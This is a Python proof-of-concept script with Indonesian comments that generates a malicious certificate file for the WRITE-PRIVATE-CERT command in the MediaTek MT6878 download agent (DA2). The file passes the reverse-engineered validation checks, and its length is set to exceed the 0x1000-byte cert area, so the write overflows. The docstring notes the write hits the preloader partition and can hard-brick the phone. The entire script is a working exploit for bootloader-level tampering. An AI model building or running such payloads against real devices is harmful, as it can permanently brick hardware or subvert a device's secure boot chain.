"""
PoC generator: DUI cert buatan untuk WRITE-PRIVATE-CERT (MT6878 DA2).

Format cert (dari decompile FUN_40040300 emmc / FUN_4003fdb8 ufs / FUN_4003ffd0 size):
  - bytes 0..2  = "MMM" (0x4d 0x4d 0x4d)  -> magic, dicek (*(u32)&0xffffff)==0x4d4d4d
  - byte 3      = bebas (di-mask)
  - bytes 6..7  = 0x0000  -> type entry pertama == 0 (dicek)
  - byte 0x1a   = 0x0e    -> bikin ukuran cert-area 0x1000 (else 0x800 / 0)
  - entry walk berhenti saat baca u32 yang (v & 0xffffff) != 0x4d4d4d
  - sisanya = padding (INI yang di-write utuh, panjang = ukuran file host)

Panjang tulis = ukuran file host (TIDAK dibatesin 0x800/0x1000 -> overflow).

PERINGATAN: write ini menimpa partisi "preloader" (bukan vendor_boot_b).
Corrupt preloader = HARD BRICK. Jangan dites sebelum paham risikonya.
"""
import struct, sys

def build_cert(total_size=0x2000, entry_type=0, pad_byte=0x41, stop_magic=0x00000000):
    """Buat cert minimal yang lolos validasi + padding sampai total_size."""
    if total_size < 0x40:
        raise ValueError("total_size minimal 0x40")
    buf = bytearray(b'\x00' * total_size)

    # entry 0 header
    buf[0:3] = b'MMM'                 # magic
    buf[3] = 0x00                      # bebas (di-mask)
    struct.pack_into('<H', buf, 6, entry_type)   # type = 0
    buf[0x1a] = 0x0e                   # -> ukuran cert-area 0x1000

    # stop walk di offset 0x38 (setelah entry type-0 size 0x38)
    struct.pack_into('<I', buf, 0x38, stop_magic)

    # padding
    for i in range(0x3c, total_size):
        buf[i] = pad_byte & 0xff

    return bytes(buf)

if __name__ == '__main__':
    size = int(sys.argv[1], 0) if len(sys.argv) > 1 else 0x2000
    out = sys.argv[2] if len(sys.argv) > 2 else 'poc_cert.bin'
    data = build_cert(total_size=size)
    open(out, 'wb').write(data)
    print('wrote %s (%d bytes, 0x%x)' % (out, len(data), len(data)))
    print('magic     :', data[0:4].hex(), ' type:', hex(struct.unpack_from('<H', data, 6)[0]))
    print('byte 0x1a :', hex(data[0x1a]), ' stop_magic@0x38:', hex(struct.unpack_from('<I', data, 0x38)[0]))
    print('validasi  : magic "MMM" OK, type==0 OK, byte0x1a==0x0e -> area 0x1000')
    print('overflow  : tulis %d byte > 0x1000 -> %s' % (len(data), 'OVERFLOW' if len(data) > 0x1000 else 'tidak overflow'))